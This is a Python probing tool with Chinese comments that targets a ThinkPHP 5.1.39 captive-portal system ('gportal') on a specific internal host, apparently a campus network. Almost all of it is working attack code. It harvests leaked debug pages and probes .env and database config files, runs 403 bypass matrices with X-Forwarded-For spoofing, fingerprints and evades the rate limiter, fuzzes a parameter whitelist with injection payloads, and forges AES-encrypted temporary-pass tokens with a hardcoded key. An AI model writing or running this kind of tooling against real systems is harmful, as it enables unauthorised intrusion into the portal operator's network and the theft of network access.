#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
gportal / ThinkPHP 5.1.39 定向探测 v3
=====================================
针对 2026-12-18 实测结果重写，只解决四件事：

  1. exc    —— 榨干 /User; 泄露的 6633B ThinkPHP 异常页（路径 / 目录树 / 类名）
  2. bypass —— 判定 /Portal 与 /backup 的 403 是 nginx 还是应用层，并跑绕过矩阵
  3. rl     —— 5 秒节流的"计数键"到底是谁（IP / 会话 / 账号 / 全局）
  4. ac     —— ac 白名单绕过（数组注入 / 类型抖动 / 同接口其它参数）
  5. temp   —— /gportal/Apass/portalTempPass 的 tdata 到底要什么格式
  6. user   —— /User/index 836B 原样 dump + action 枚举

纯标准库，Termux 可直接跑。
    python3 probe3.py bypass --host http://10.101.0.3
"""

import argparse
import base64
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

from aes_core import encrypt_cbc, decrypt_cbc, zero_pad, zero_unpad

KEY = b"1234567887654321"
UA = ("Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

THROTTLE_HINT = "操作过于频繁"
FORBIDDEN_HINT = "error: forbidden"


# ----------------------------------------------------------------- HTTP --

class Resp:
    __slots__ = ("status", "headers", "body", "ms")

    def __init__(self, status, headers, body, ms):
        self.status = status
        self.headers = headers
        self.body = body
        self.ms = ms

    @property
    def text(self):
        return self.body.decode("utf-8", "replace")

    @property
    def size(self):
        return len(self.body)

    def head(self, n=140):
        return re.sub(r"\s+", " ", self.text)[:n]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **kw):
        return None


class Client:
    """带全局节流闸门的极简客户端。"""

    def __init__(self, host, delay=0.0, timeout=12, cookie=None):
        self.host = host.rstrip("/")
        self.delay = delay
        self.timeout = timeout
        self.cookie = cookie
        self._last = 0.0

    def gate(self):
        if self.delay > 0:
            wait = self.delay - (time.time() - self._last)
            if wait > 0:
                time.sleep(wait)
        self._last = time.time()

    def get(self, path, headers=None, cookie=None, follow=False):
        return self.req(path, "GET", None, headers, cookie, follow)

    def post(self, path, data, headers=None, cookie=None, follow=False):
        return self.req(path, "POST", data, headers, cookie, follow)

    def req(self, path, method="GET", data=None, headers=None,
            cookie=None, follow=False):
        url = path if path.startswith("http") else self.host + path
        # 非 ASCII / 空格必须编码，否则 urllib 在 ascii 上直接抛
        url = urllib.parse.quote(url, safe=":/?#[]@!$&'()*+,;=%~")
        body = urllib.parse.urlencode(data, doseq=True).encode() if data else None
        self.gate()
        r = urllib.request.Request(url, data=body, method=method)
        r.add_header("User-Agent", UA)
        r.add_header("Accept", "*/*")
        ck = cookie if cookie is not None else self.cookie
        if ck:
            r.add_header("Cookie", ck)
        for k, v in (headers or {}).items():
            r.add_header(k, v)
        handlers = [] if follow else [NoRedirect()]
        opener = urllib.request.build_opener(*handlers)
        t0 = time.time()
        try:
            resp = opener.open(r, timeout=self.timeout)
            return Resp(resp.status, resp.headers, resp.read(), time.time() - t0)
        except urllib.error.HTTPError as e:
            return Resp(e.code, e.headers, e.read(), time.time() - t0)
        except Exception as e:
            return Resp(-1, {}, str(e).encode(), time.time() - t0)


def judge(r):
    """把响应归类成一句话，用来区分 nginx 层 / 应用层。"""
    t = r.text
    if r.status == -1:
        return "ERR"
    if r.status == 403:
        if FORBIDDEN_HINT in t:
            return "403-APP"
        low = t.lower()
        if len(r.body) < 400 and ("nginx" in low or "<center>" in low):
            return "403-NGINX"
        return "403-OTHER"
    if r.status == 200:
        if "thinkphp" in t.lower() or "exception" in t.lower():
            return "200-EXC"
        return "200"
    if r.status == 404:
        return "404-EXC" if len(r.body) > 2000 else "404"
    return str(r.status)


def throttled(r):
    return r.status != -1 and THROTTLE_HINT in r.text


# ------------------------------------------------------- 异常页解析 ----

PATH_RE = re.compile(
    r"(?:[A-Za-z]:\\[^<>\"'\r\n\t]+?\.(?:php|inc|json|ini|log)"
    r"|/(?:www|home|var|opt|usr|data|root|srv)/[^<>\"'\s()\[\]{}]+?"
    r"\.(?:php|inc|json|ini|log|sql|conf|phtml))"
)
TITLE_RE = re.compile(r"<title>(.*?)</title>", re.S | re.I)


def clean_path(p):
    p = p.strip().strip("\"'.,;:)")
    p = p.replace("\\", "/")
    return p


def parse_exception(html):
    """从 TP 5.1 debug 异常页里抽路径、目录树、关键行。"""
    paths = []
    for m in PATH_RE.finditer(html):
        p = clean_path(m.group(0))
        if p not in paths:
            paths.append(p)

    title = (TITLE_RE.search(html) or [None, ""])[1]
    title = re.sub(r"<[^>]+>", " ", title).strip()

    # TP 异常页把错误信息放在 <h1> 或 class="exception"
    msg = ""
    for pat in (r"<h1[^>]*>(.*?)</h1>", r'class="exception"[^>]*>(.*?)</div>'):
        m = re.search(pat, html, re.S | re.I)
        if m:
            msg = re.sub(r"<[^>]+>", " ", m.group(1))
            msg = re.sub(r"\s+", " ", msg).strip()
            break

    # 目录树：把路径按目录聚合
    tree = {}
    for p in paths:
        d = os.path.dirname(p)
        tree.setdefault(d, []).append(os.path.basename(p))

    return {"title": title, "message": msg, "paths": paths, "tree": tree}


def cmd_exc(c):
    print("[*] 抓异常页  /Giportal/index.php/User;")
    r = c.get("/Giportal/index.php/User;")
    print("    %s  %dB  %s" % (judge(r), r.size, r.head(120)))
    if r.status == -1:
        return
    with open("exc_user.html", "wb") as f:
        f.write(r.body)
    info = parse_exception(r.text)

    print("\n=== 异常页内容 ===")
    print("标题 :", info["title"] or "(空)")
    print("信息 :", info["message"] or "(未解析到, 打开 exc_user.html 看)")

    if not info["paths"]:
        print("\n[!] 没抽到绝对路径。可能 app_debug 关了，只留下通用 404 页。")
        print("    看 exc_user.html 里有没有 Trace / 环境变量 区块。")
        return

    print("\n=== 泄露路径 (%d 条) ===" % len(info["paths"]))
    for p in info["paths"]:
        print("  ", p)

    print("\n=== 目录树 ===")
    for d in sorted(info["tree"]):
        print("  %s/" % d)
        for f in sorted(info["tree"][d]):
            print("      %s" % f)

    # 从路径里推项目根
    roots = set()
    for p in info["paths"]:
        m = re.match(r"(/(?:www/wwwroot|home/wwwroot|var/www|data/wwwroot)/[^/]+)", p)
        if m:
            roots.add(m.group(1))
    probes = ("/runtime/log/", "/runtime/log/202612/01.log",
              "/runtime/log/202612/", "/runtime/", "/application/",
              "/thinkphp/", "/vendor/", "/.env", "/config/database.php",
              "/public/runtime/log/")
    if roots:
        print("\n=== 疑似项目根 ===")
        for root in sorted(roots):
            name = re.sub(r"^/(?:www/wwwroot|home/wwwroot|var/www|data/wwwroot)",
                          "", root)
            print("  %s   (URL 前缀候选: '%s' 或 '')" % (root, name))
            for probe in probes:
                for prefix in (name, ""):
                    rr = c.get(prefix + probe)
                    tag = judge(rr)
                    if tag == "404" or tag == "404-EXC" or rr.status == 404:
                        continue
                    print("     %-34s %-9s %6dB  %s"
                          % (prefix + probe, tag, rr.size, rr.head(80)))


# --------------------------------------------------------- 路由绕过 ----

def build_matrix(ctrl):
    """一个控制器名的所有绕过变体。"""
    g = "/Giportal/index.php"
    return [
        ("%s/%s" % (g, ctrl), "基线"),
        ("%s/%s/index" % (g, ctrl), ""),
        ("%s/%s/" % (g, ctrl), ""),
        ("%s/%s/index/" % (g, ctrl), ""),
        ("%s/%s.json" % (g, ctrl), "响应类型后缀"),
        ("%s/%s/index.json" % (g, ctrl), ""),
        ("%s/%s.html" % (g, ctrl), ""),
        ("%s/%s;" % (g, ctrl), "分号断路由"),
        ("%s/%s/index;" % (g, ctrl), ""),
        ("%s/%s/;" % (g, ctrl), ""),
        ("%s//%s" % (g, ctrl), "双斜杠"),
        ("%s/./%s" % (g, ctrl), "./ 归一化"),
        ("%s/%%2e/%s" % (g, ctrl), "编码 ./"),
        ("%s/%%2f%s" % (g, ctrl), "编码 /"),
        ("%s/%s%%2f" % (g, ctrl), "尾编码 /"),
        ("%s/%s%%00" % (g, ctrl), "截断"),
        ("%s/%s%%20" % (g, ctrl), "尾空格"),
        ("%s/%s?" % (g, ctrl), "空 query"),
        ("%s/%s#/" % (g, ctrl), "片段"),
        ("%s?s=/%s/index" % (g, ctrl), "?s= 改写(模块已定)"),
        ("%s?s=/%s" % (g, ctrl), ""),
        ("%s?s=%%2f%s%%2findex" % (g, ctrl), "?s= 编码"),
        ("/index.php?s=/Giportal/index/%s" % ctrl, "?s= 根入口"),
        ("/index.php?s=/Giportal/%s/index" % ctrl, ""),
        ("/Giportal/?s=/%s/index" % ctrl, "静态入口"),
        ("/index.php?g=Giportal&c=%s&a=index" % ctrl, "兼容模式"),
        ("/index.php?g=Giportal&c=%s" % ctrl, ""),
    ]


def run_bypass(c, ctrl, extra_headers, label):
    print("\n" + "=" * 62)
    print("控制器: %s   (%s)" % (ctrl, label))
    print("=" * 62)
    hits = []
    for path, note in build_matrix(ctrl):
        r = c.get(path)
        tag = judge(r)
        print("  %-52s %-10s %6dB  %s" % (path, tag, r.size, (note or r.head(50))))
        if tag in ("200", "200-EXC") or (r.status in (302, 301, 500)):
            hits.append((path, tag, r.size))
        for hk, hv in extra_headers:
            # 只对基线做 header 变形，省请求
            if path != "/Giportal/index.php/%s" % ctrl:
                continue
            rr = c.get(path, headers={hk: hv})
            print("      +%-22s %-10s %6dB" % (hk, judge(rr), rr.size))
            if judge(rr) in ("200", "200-EXC"):
                hits.append((path + " [%s: %s]" % (hk, hv), judge(rr), rr.size))
    if hits:
        print("\n  >>> 不是 403 的候选:")
        for h in hits:
            print("      ", h)
    return hits


def cmd_bypass(c):
    hdr = [
        ("X-Forwarded-For", "127.0.0.1"),
        ("X-Real-IP", "127.0.0.1"),
        ("X-Client-IP", "127.0.0.1"),
        ("Forwarded", "for=127.0.0.1"),
        ("X-Originating-IP", "127.0.0.1"),
    ]
    a = run_bypass(c, "Portal", hdr, "后台入口")
    b = run_bypass(c, "backup", hdr, "新发现, 疑似备份/导出")
    print("\n" + "=" * 62)
    print("结论怎么读")
    print("  出现 403-NGINX → deny 在 nginx 层, 上面标 '不是 403' 的那条直接能用")
    print("  全程 403-APP  → 白名单在控制器里, 走 ?s= 无效, 得换路线(见 README)")


# --------------------------------------------------------- 节流指纹 ----

def cmd_rl(c):
    """判断 5 秒节流的计数键。每组之间强制等 7 秒清窗口。"""
    print("[*] 节流指纹 —— 每轮开始前静默 7s 清一次窗口\n")
    probe = "/Giportal/index.php/User/index"
    c.delay = 0.0

    def quiet():
        time.sleep(7.5)

    def pair(label, fn):
        quiet()
        r1 = fn()
        r2 = fn()
        v1, v2 = throttled(r1), throttled(r2)
        state = "第一发就限" if v1 else ("第二发被限" if v2 else "都没限")
        print("  %-30s %-12s  #1 %s/%dB  #2 %s/%dB"
              % (label, state, judge(r1), r1.size, judge(r2), r2.size))
        return v1, v2

    print("[A] 同一端点背靠背（无 cookie）")
    pair("同端点 x2", lambda: c.get(probe))

    print("\n[B] 两个不同端点背靠背（判全局 or 单端点计数）")
    quiet()
    r1 = c.get(probe)
    r2 = c.get("/Giportal/index.php/backup")
    print("  %-30s #1 %s  #2 %s  → 第二发被限=%s"
          % ("User/index → backup", judge(r1), judge(r2), throttled(r2)))

    print("\n[C] 换会话（每次先取新 PHPSESSID）")
    quiet()

    def fresh_session():
        s = c.get("/gportal/web/login?wlanuserip=1.1.1.1&wlanacname=sdjsxy"
                  "&pagetype=login&logintype=1")
        sc = s.headers.get("Set-Cookie", "")
        m = re.search(r"PHPSESSID=([^;]+)", sc)
        ck = "PHPSESSID=%s" % m.group(1) if m else None
        return c.get(probe, cookie=ck)

    r1 = fresh_session()
    r2 = fresh_session()
    print("  %-30s 第二发被限=%s  (False → 计数键可能是会话, 每次换 cookie 即绕过)"
          % ("新 session x2", throttled(r2)))

    print("\n[D] 换 X-Forwarded-For（判是否用代理头算 IP）")
    quiet()
    r1 = c.get(probe, headers={"X-Forwarded-For": "10.0.0.1"})
    r2 = c.get(probe, headers={"X-Forwarded-For": "10.0.0.2"})
    print("  %-30s 第二发被限=%s  (False → 限流用了 XFF, 可绕)"
          % ("XFF 变更 x2", throttled(r2)))

    print("\n[E] 带 cache-buster（判是否按完整 URI 计数）")
    quiet()
    r1 = c.get(probe + "?_=%d" % int(time.time()))
    r2 = c.get(probe + "?_=%d" % (int(time.time()) + 1))
    print("  %-30s 第二发被限=%s" % ("随机 query x2", throttled(r2)))

    print("\n[F] 登录接口是否也带这个节流")
    quiet()
    r1 = c.post("/gportal/Web/loginAction", {"data": "x", "iv": "yy"})
    r2 = c.post("/gportal/Web/loginAction", {"data": "x", "iv": "yy"})
    print("  %-30s #1 %s  #2 被限=%s" % ("loginAction x2", judge(r1), throttled(r2)))

    print("\n[G] 换账号是否换计数桶")
    quiet()
    r1 = c.get(probe + "?ac=aaaa")
    r2 = c.get(probe + "?ac=bbbb")
    print("  %-30s 第二发被限=%s" % ("ac 变更 x2", throttled(r2)))

    print("\n[*] 解读:")
    print("    [A] 第二发被限 + [C] 换 cookie 后不限 → 按会话, 换 cookie 就无限")
    print("    [A] 第二发被限 + [C] 仍限 + [D] 换 XFF 仍限 → 按真实 IP, 只能降频或多机")
    print("    [A] 第一发就限 → 全局单桶, 每 5 秒只有一发, 只打 oracle")


# ------------------------------------------------------- ac 白名单 ----

AC_CASES = [
    ("demo", "基线"),
    ("demo'", "单引号"),
    ("demo%27", "单引号(已编码)"),
    ("demo%00", "空字节"),
    ("demo%0d%0a", "CRLF"),
    ("demo%20", "尾空格"),
    ("demo%2e%2e%2f", "路径穿越"),
    ("%2a", "*"),
    ("%ff", "非法字节"),
    ("ｄｅｍｏ", "全角"),
    ("demo@x.com", "白名单内字符"),
    ("demo_1.2", "白名单内字符2"),
]


def cmd_ac(c, endpoint):
    print("[*] ac 白名单矩阵 —— endpoint = %s\n" % endpoint)
    results = {}
    for val, note in AC_CASES:
        r = c.get(endpoint + ("&" if "?" in endpoint else "?") + "ac=" + val)
        results[val] = (judge(r), r.size, r.text[:120])
        print("  ac=%-16s %-10s %6dB  %s"
              % (val, judge(r), r.size, re.sub(r"\s+", " ", r.text)[:90]))

    print("\n[类型抖动] 数组 / 重复参数 / 嵌套")
    for q, note in [
        ("ac[]=demo", "数组"),
        ("ac[0]=demo", "数组下标"),
        ("ac[0]=demo&ac[1]=x", "多元素"),
        ("ac=demo&ac=other", "重复参数(HPP)"),
        ("ac[demo]=1", "关联数组"),
        ("ac=1&ac[]=2", "混合"),
    ]:
        r = c.get(endpoint + ("&" if "?" in endpoint else "?") + q)
        print("  %-24s %-10s %6dB  %s"
              % (q, judge(r), r.size, re.sub(r"\s+", " ", r.text)[:90]))
        if r.status == 500:
            print("       ^ 500 = 校验被绕过但下游崩了, 这条最有价值")

    print("\n[同接口其它参数有没有罩子]")
    for p in ("wlanuserip", "sta_ip", "ip", "mac", "user_account", "id", "name"):
        r = c.get(endpoint + ("&" if "?" in endpoint else "?") + p + "=%27")
        print("  %-14s=%%27   %-10s %6dB  %s"
              % (p, judge(r), r.size, re.sub(r"\s+", " ", r.text)[:90]))

    print("\n[*] 判据: 返回 'ac is not valid' 说明被拦; 500/其它 info 说明进去了")


# ------------------------------------------------------ 临时通行证 ----

def cmd_temp(c):
    print("[*] portalTempPass —— 先探它认什么格式\n")
    ep = "/gportal/Apass/portalTempPass"

    # 先拿一个真实 iv（页面下发）
    page = c.get("/gportal/web/login?wlanuserip=172.25.202.114&wlanacname=sdjsxy"
                 "&pagetype=login&logintype=1")
    m = re.search(r'name="iv"\s+value="([^"]+)"', page.text) or \
        re.search(r'id="iv"\s+value="([^"]+)"', page.text)
    iv = m.group(1) if m else "1234567887654321"
    print("    页面 iv =", iv, " (页面 %dB)" % page.size)

    plain_cases = [
        ("mac=AA:BB:CC:DD:EE:FF", "只有 mac"),
        ("mac=AA:BB:CC:DD:EE:FF&ip=172.25.202.114", "mac+ip"),
        ("mac=aabbccddeeff", "mac 无分隔"),
        ("ip=172.25.202.114", "只有 ip"),
        ("wlanuserip=172.25.202.114&wlanacname=sdjsxy", "portal 参数"),
        ("ac=sdjsxy&mac=AA:BB:CC:DD:EE:FF&ip=172.25.202.114", "全套"),
        ('{"mac":"AA:BB:CC:DD:EE:FF"}', "JSON"),
        ("tdata=test", "嵌套"),
    ]

    def show(label, r):
        t = re.sub(r"\s+", " ", r.text)[:110]
        print("  %-34s %-8s %5dB  %s" % (label, judge(r), r.size, t))

    print("\n[明文 tdata —— 看错误信息的措辞变化]")
    for pt, note in plain_cases:
        r = c.post(ep, {"tdata": pt})
        show("明文 " + note, r)

    print("\n[加密 tdata —— 用已知 key 自己造]")
    for pt, note in plain_cases:
        ct = encrypt_cbc(zero_pad(pt.encode()), KEY, iv.encode()[:16].ljust(16, b"\0"))
        b64 = base64.b64encode(ct).decode()
        r = c.post(ep, {"tdata": b64})
        show("AES " + note, r)

    print("\n[别的字段名]")
    for field in ("data", "td", "t", "pass", "token"):
        ct = encrypt_cbc(zero_pad(b"mac=AA:BB:CC:DD:EE:FF"), KEY,
                         iv.encode()[:16].ljust(16, b"\0"))
        r = c.post(ep, {field: base64.b64encode(ct).decode(), "iv": iv})
        show("字段 " + field, r)

    print("\n[*] 判据: 错误信息从 'tdata is empty' 变成别的（格式错/mac 错/参数错）")
    print("    就说明它开始解析了 —— 那串报错就是字段名的字典。")


# --------------------------------------------------------- User 页 ----

ACTIONS = ["index", "login", "info", "list", "query", "export", "import",
           "edit", "add", "save", "del", "detail", "check", "search",
           "getList", "index.json", "config", "test"]


def cmd_user(c):
    print("[*] /User/index 原样 dump\n")
    for p in ("/Giportal/index.php/User", "/Giportal/index.php/User/index",
              "/Giportal/index.php/User/index.json",
              "/Giportal/index.php/User/index.xml",
              "/Giportal/index.php/User/index.html"):
        r = c.get(p)
        print("  %-42s %-10s %5dB  %s"
              % (p, judge(r), r.size, re.sub(r"\s+", " ", r.text)[:100]))

    r = c.get("/Giportal/index.php/User/index")
    open("user_index.html", "wb").write(r.body)
    print("\n  --- body 前 800 字 ---")
    print(r.text[:800])
    print("\n  --- 响应头 ---")
    for k, v in r.headers.items():
        print("    %s: %s" % (k, v))

    print("\n[action 枚举 —— 看 '方法不存在' / '控制器不存在' 的区别]")
    for a in ACTIONS:
        rr = c.get("/Giportal/index.php/User/" + a)
        t = re.sub(r"\s+", " ", rr.text)
        flag = ""
        if "方法不存在" in t or "method not exist" in t.lower():
            flag = "  ← 方法不存在(控制器真实存在)"
        elif rr.status == 200 and rr.size > 1000:
            flag = "  ← 200 有内容"
        print("  %-14s %-9s %5dB %s" % (a, judge(rr), rr.size, flag))


# ------------------------------------------------------------- main ----

def main():
    ap = argparse.ArgumentParser(description="gportal / TP5.1.39 定向探测 v3")
    ap.add_argument("cmd", choices=["exc", "bypass", "rl", "ac", "temp",
                                    "user", "all"])
    ap.add_argument("--host", default="http://10.101.0.3")
    ap.add_argument("--delay", type=float, default=5.5,
                    help="两次请求间隔, 默认 5.5s 匹配服务端节流")
    ap.add_argument("--timeout", type=float, default=12)
    ap.add_argument("--cookie", default=None)
    ap.add_argument("--ac-endpoint", default="/Giportal/index.php/User/index")
    a = ap.parse_args()

    c = Client(a.host, delay=a.delay, timeout=a.timeout, cookie=a.cookie)

    t0 = time.time()
    if a.cmd in ("exc", "all"):
        cmd_exc(c)
    if a.cmd in ("bypass", "all"):
        cmd_bypass(c)
    if a.cmd in ("rl", "all"):
        cmd_rl(c)
    if a.cmd in ("ac", "all"):
        cmd_ac(c, a.ac_endpoint)
    if a.cmd in ("temp", "all"):
        cmd_temp(c)
    if a.cmd in ("user", "all"):
        cmd_user(c)
    print("\n[*] 用时 %.0fs" % (time.time() - t0))


if __name__ == "__main__":
    main()
